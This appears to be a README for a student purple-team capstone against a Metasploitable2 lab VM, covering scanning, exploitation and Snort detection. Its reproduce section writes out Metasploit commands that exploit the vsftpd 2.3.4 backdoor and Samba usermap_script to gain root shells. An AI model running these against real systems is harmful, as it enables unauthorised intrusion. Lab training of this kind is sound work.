# Week 8 Cybersecurity Capstone — Metasploitable2 Purple-Team Assessment

Hands-on capstone exercise covering network enumeration, automated vulnerability scanning, controlled
exploitation, and purple-team detection engineering against a deliberately vulnerable Metasploitable2
virtual machine.

## Lab Environment

| Component | Details |
|---|---|
| Attacker | Kali Linux, `192.168.56.102` (host-only, `eth1`) |
| Target | Metasploitable2, `192.168.56.103` |
| Network | VirtualBox Host-Only `192.168.56.0/24` (isolated lab network) |
| Tools | Nmap, Metasploit Framework, Greenbone OpenVAS/GVM, Snort 3, auditd |

All activity was confined to an isolated host-only network against a self-owned training VM. No
production or third-party systems were accessed.

## Repository Structure

```
.
├── Week8_Capstone_Report.pdf          # Full 15+ page report (all tasks, findings, risk, lessons)
├── Week8_Capstone_Presentation.pptx   # 12-slide summary deck
├── CheatSheet_Detection_Coverage_Matrix.md
├── Notes/                             # 9 theoretical write-ups (PTES, Metasploit, scanning vs
│                                       #   exploitation, privilege escalation, password attacks,
│                                       #   purple teaming, reporting, MITRE ATT&CK mapping)
├── Findings/                          # Screenshots: Nmap scans, exploit proof-of-access, GVM scan,
│                                       #   Snort alerts, rule-validation evidence
└── README.md
```

## Task Summary

1. **Reconnaissance & Enumeration** — Full Nmap scan (`-sV -sC -p-`) identified vsftpd 2.3.4 and an
   exposed Samba service as high-risk outdated services.
2. **Vulnerability Scanning** — Greenbone OpenVAS/GVM scan corroborated manual findings and surfaced
   additional legacy-service issues.
3. **Controlled Exploitation** — Successfully exploited:
   - vsftpd 2.3.4 backdoor (**CVE-2011-2523**) → root shell
   - Samba `usermap_script` (**CVE-2007-2447**) → root shell
4. **Purple-Team Detection** — Replayed a port scan, SSH brute-force, and an Atomic Red Team test
   against Snort 3 + auditd. Snort initially missed the port scan (detection gap).
5. **Closing the Gap** — Authored and validated a new custom Snort rule to detect high-rate SYN scans.
6. **Detection Coverage Matrix** — 15-row matrix mapping every attack step to its MITRE ATT&CK
   technique, telemetry source, and detection status before/after remediation.

Full detail, screenshots, and analysis are in `Week8_Capstone_Report.pdf`.

## Note on Tooling Substitution

The originally assigned SIEM (Wazuh) could not be installed on the lab VM: the environment had only
1.9 GB RAM / 2 CPU cores, below Wazuh's documented 4 GB / 2-core minimum. Forcing the install risked
crashing the VM mid-exercise. **auditd** (Linux's built-in host audit framework) was used instead as a
resource-appropriate substitute that serves the same purpose — host-based telemetry for detection. This
decision is documented transparently in the report (Section 7) rather than presented as the originally
assigned tool.

## How to Reproduce

```bash
# Enumeration
nmap -sV -sC -p- 192.168.56.103

# Exploitation (inside msfconsole)
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.103
exploit

use exploit/multi/samba/usermap_script
set RHOSTS 192.168.56.103
set LHOST 192.168.56.102
exploit

# Detection (Snort, on the attacker's host-only interface)
sudo snort -i eth1 -A alert_fast -c /etc/snort/snort.lua -l /var/log/snort
```

## Author

Week 8 — DG Internship Hub Cybersecurity Track, December 2026.
